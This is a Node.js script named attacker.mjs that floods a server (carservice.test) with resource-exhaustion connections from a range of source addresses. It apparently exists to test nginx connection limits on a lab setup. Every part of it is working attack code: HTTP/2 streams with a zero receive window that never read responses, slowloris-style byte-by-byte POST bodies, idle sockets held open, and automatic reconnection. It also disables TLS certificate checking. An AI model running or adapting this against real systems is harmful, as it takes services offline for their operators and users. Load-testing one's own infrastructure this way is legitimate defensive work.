// attacker.mjs <first> <last> <seconds>: what somebody can do who has the addresses 198.18.9.<first> to <last>. Each holds the
// 100 connections that nginx gives one address, and opens every one again as soon as it is closed:
// 70 ask for the files of the app and for the API and never take an answer, which nginx then has to keep, 15 send a body
// byte by byte, and 15 say nothing at all.
import http2 from 'node:http2';
import net from 'node:net';
import tls from 'node:tls';

const [first, last, seconds] = process.argv.slice(2).map(Number);
const host = 'carservice.test';
const port = 8443;
// The certificate is from pebble, which nobody trusts.
process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';
process.removeAllListeners('warning');
let opened = 0;

const again = (open, address) => setTimeout(() => open(address), 200);
const connect = (localAddress) => net.connect({ host, port, localAddress });
function secure(address, ALPNProtocols) {
  const below = connect(address);
  below.on('error', () => {});
  return tls.connect({ socket: below, servername: host, ALPNProtocols });
}

const page = await (await fetch(`https://${host}:${port}/`)).text();
const files = [...page.matchAll(/"((?:chunk|main)-[A-Z0-9]{8}\.js)"/g)].map(([, name]) => `/${name}`);
const paths = [...files, '/api/v1/auth/csrf'];

function takeNothing(address) {
  const connection = http2.connect(`https://${host}:${port}`, {
    createConnection: () => secure(address, ['h2']),
    settings: { initialWindowSize: 0 },
  });
  connection.on('connect', () => (opened += 1));
  connection.on('error', () => {});
  connection.on('close', () => again(takeNothing, address));
  for (let n = 0; n < 128; n++) {
    connection.request({ ':path': paths[n % paths.length], 'accept-encoding': 'gzip' }).on('error', () => {});
  }
}

function sendSlowly(address) {
  const socket = secure(address, ['http/1.1']);
  socket.on('error', () => {});
  socket.on('secureConnect', () => {
    opened += 1;
    socket.write(`POST /api/v1/auth/login HTTP/1.1\r\nHost: ${host}\r\nContent-Type: application/json\r\nContent-Length: 60000\r\n\r\n{`);
  });
  const drip = setInterval(() => socket.destroyed || socket.write('x'), 3000);
  socket.on('close', () => {
    clearInterval(drip);
    again(sendSlowly, address);
  });
}

function sayNothing(address) {
  const socket = connect(address);
  socket.on('connect', () => (opened += 1));
  socket.on('error', () => {});
  socket.on('close', () => again(sayNothing, address));
}

for (let n = first; n <= last; n++) {
  const address = `198.18.9.${n}`;
  for (let i = 0; i < 70; i++) takeNothing(address);
  for (let i = 0; i < 15; i++) sendSlowly(address);
  for (let i = 0; i < 15; i++) sayNothing(address);
}
setTimeout(() => {
  console.log(`198.18.9.${first} to ${last}: ${opened} connections opened in ${seconds} s`);
  process.exit();
}, seconds * 1000);
